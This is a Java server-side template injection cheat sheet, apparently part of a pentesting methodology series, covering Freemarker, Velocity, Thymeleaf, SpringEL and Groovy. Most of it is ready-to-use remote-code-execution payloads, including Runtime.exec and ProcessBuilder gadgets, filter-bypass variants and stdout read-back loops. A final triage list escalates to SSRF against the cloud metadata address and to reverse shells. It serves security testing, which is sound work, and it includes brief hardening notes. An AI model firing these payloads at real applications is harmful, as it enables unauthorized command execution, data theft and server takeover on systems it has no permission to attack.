# Java / JVM engines — Freemarker, Velocity, Thymeleaf, SpringEL, Groovy

Java template SSTI reaches RCE through the JVM class graph: `java.lang.Runtime`,
`ProcessBuilder`, reflection, and engine "utility" classes. Each engine exposes a
different door. Fingerprint first (`01`), then pick the matching section. Sources:
[PortSwigger research](https://portswigger.net/research/server-side-template-injection),
[HackTricks — Java SSTI](https://book.hacktricks.xyz/pentesting-web/ssti-server-side-template-injection),
[PayloadsAllTheThings — Java](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection#java),
[Snyk — Thymeleaf injection](https://snyk.io/blog/thymeleaf-injection/).

Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

---

## 1. Freemarker

**Detect:** `${7*7}`→49; `<#assign x=1>${x}` works; `${"z"?upper_case}`→Z. Alt syntax
`[#assign ...]` / `[=x]` when `<#...>` is filtered.

**▸ F-1. `Execute` utility (canonical RCE).**
```
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
${"freemarker.template.utility.Execute"?new()("id")}                      ★
```

**▸ F-2. `ObjectConstructor` → arbitrary object → ProcessBuilder.**
```
<#assign oc="freemarker.template.utility.ObjectConstructor"?new()>
${oc("java.lang.ProcessBuilder",["id"]).start()}
```

**▸ F-3. `JythonRuntime` / `freemarker.template.utility.*`.** Other shipped utilities.
```
<#assign value="freemarker.template.utility.JythonRuntime"?new()>${value("...")}
```

**▸ F-4. `?api` to reach restricted internals.** When method access is partly locked.
```
${object?api.getClass().getResource("/").getPath()}            # pivot via ?api
```

**⚑ Hardening & CVEs.** Secure setups set `Configuration.setNewBuiltinClassResolver(...)`
or `TemplateClassResolver.SAFER_RESOLVER`, which blocks `?new()` on `ObjectConstructor`/
`Execute`/`JythonRuntime`. Real-world bypass/abuse when an admin controls templates:
[CVE-2024-45747 — GeoServer FreeMarker SSTI → OS command exec + arbitrary file read/write](https://www.wiz.io/vulnerability-database/cve/cve-2024-45747)
(fixed GeoServer 2.27.0). Freemarker is often reachable only by authenticated admins, so
note the privilege context in the report.

## 2. Velocity

**Detect:** `#set($x=7*7)$x`→49; `$class`, `#foreach`, `#set` present.

**▸ V-1. ClassTool `$class.inspect` → Runtime.exec.**
```
#set($x=$class.inspect("java.lang.Runtime").type.getRuntime().exec("id"))$x.waitFor()   ★
$class.inspect("java.lang.Runtime").type.getRuntime().exec("sleep 5").waitFor()          # time-confirm
```

**▸ V-2. Full stdout read-back loop.** Stream the command output into the response.
```
#set($s=$class.inspect("java.lang.String").type)
#set($p=$class.inspect("java.lang.Runtime").type.getRuntime().exec("id"))
#set($i=$p.getInputStream())#foreach($b in [1..$i.available()])$s.valueOf($i.read())#end
```

**▸ V-3. `forName` reflection (older ClassTool / `$class.forName`).**
```
#set($c=$class.forName("java.lang.Runtime"))...     # when inspect() is restricted
```

**▸ V-4. Chain via a passed object's class loader.** When ClassTool is absent.
```
#set($e=$string.class.forName("java.lang.Runtime").getRuntime().exec("id"))
```

**⚑** A `SecureUberspector` / Velocity "secure" config strips `getClass`/reflection. Then
fall back to whatever methods the passed context objects expose (gadget-hunting).

## 3. Thymeleaf (Spring)

Thymeleaf RCE rides on **SpringEL** evaluated inside expressions. The classic sink is a
view name / fragment that reflects user input, plus **expression preprocessing** `__${...}__`.

**Detect:** `[[${7*7}]]`→49 (inline); `__${7*7}__::.x` preprocesses; dialect delimiters
`${ }` `*{ }` `#{ }` `@{ }` `~{ }`.

**▸ T-1. Preprocessing `__${...}__` (the famous one).** Evaluates even in restricted spots.
```
__${T(java.lang.Runtime).getRuntime().exec("id")}__::.x
__${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec("id").getInputStream()).next()}__::.x
```
URL-encoded in a path/param:
```
/path?lang=__$%7bT(java.lang.Runtime).getRuntime().exec(%22id%22)%7d__::.x
```

**▸ T-2. Inline expression `[[ ]]` / `[( )]`.** When output is inlined into the view.
```
[[${T(java.lang.Runtime).getRuntime().exec('id')}]]
[(${T(java.lang.Runtime).getRuntime().exec('id')})]
```

**▸ T-3. Fragment-selector abuse `~{...}`.** Inject EL through a fragment expression.
```
~{__${T(java.lang.Runtime).getRuntime().exec("id")}__}
```

**▸ T-4. Controller view-name injection.** If a controller returns a user-controlled String
view name without a leading `redirect:`/`forward:`, Thymeleaf resolves it as an expression.

**⚑ 2026 bypasses.** Thymeleaf's own protections were bypassed in
[CVE-2026-40477 / CVE-2026-40478 (expression-execution bypass → SSTI)](https://nvd.nist.gov/vuln/detail/cve-2026-40477)
(≤3.1.3). When direct `T(...)` is blocked, try preprocessing, fragment expressions, or the
version-specific bypass.

## 4. Spring Expression Language (SpringEL) — raw

Wherever an app evaluates user input as SpringEL (Spring Security annotations, `@Value`,
`SpelExpressionParser`, some error pages), you get RCE directly:

**▸ S-1. `T(...)` static type reach.**
```
#{T(java.lang.Runtime).getRuntime().exec('id')}
${T(java.lang.Runtime).getRuntime().exec('id')}
T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec(new String[]{"id"}).getInputStream())
```

**▸ S-2. `new ProcessBuilder` (when `T()` filtered).**
```
new java.lang.ProcessBuilder({'id'}).start()
new java.lang.ProcessBuilder(new java.lang.String[]{'bash','-c','id'}).start()
```

**▸ S-3. Reflection via `getClass`.**
```
''.getClass().forName('java.lang.Runtime').getMethods()[‹N›].invoke(...)
```

## 5. Groovy (GStringTemplate, GroovyShell, Spring Groovy)

Groovy templates run full Groovy — any Groovy RCE primitive works:

**▸ G-1. `.execute()`.**
```
${"id".execute().text}                  ★
${["id"].execute().text}
${new ProcessBuilder(["id"]).start().text}
```

**▸ G-2. No-space / no-quote variants.** Replace spaces with `/**/`, build strings from char codes.
```
${x=new String();for(i in[105,100]){x+=((char)i).toString()};x.execute().text}
${"id".execu/**/te().text}
```

**▸ G-3. `Eval` / `GroovyShell`.** When a dynamic-eval sink is reachable.
```
${evaluate('"id".execute().text')}
```

---

## Java SSTI triage order

1. Fingerprint the `${ }` engine (`01` §D): Freemarker (`<#assign>`), Velocity (`#set`),
   Thymeleaf (`[[ ]]`/`__${}__`), Mako-if-Python, JSP-EL (`${pageContext}`).
2. Try the engine's canonical gadget: Freemarker `Execute?new()`, Velocity
   `$class.inspect("java.lang.Runtime")`, Thymeleaf `__${T(java.lang.Runtime)...}__::.x`,
   SpringEL `T(java.lang.Runtime).getRuntime().exec('id')`, Groovy `"id".execute().text`.
3. Blocked by a class resolver / secure uberspector / expression restriction? Check the
   **engine version** against the CVEs above; try `?api`, `new ProcessBuilder`, reflection,
   or gadget-hunting on passed objects.
4. Need output back? Use the read-back loop (Velocity `§V-2`) or wrap stdout in a `Scanner`
   (Thymeleaf `§T-1`). No output at all → `08-blind-and-oob.md`.
5. Escalate to file read/write, SSRF (`<#include "http://169.254.169.254/...">`), reverse
   shell (`09`).
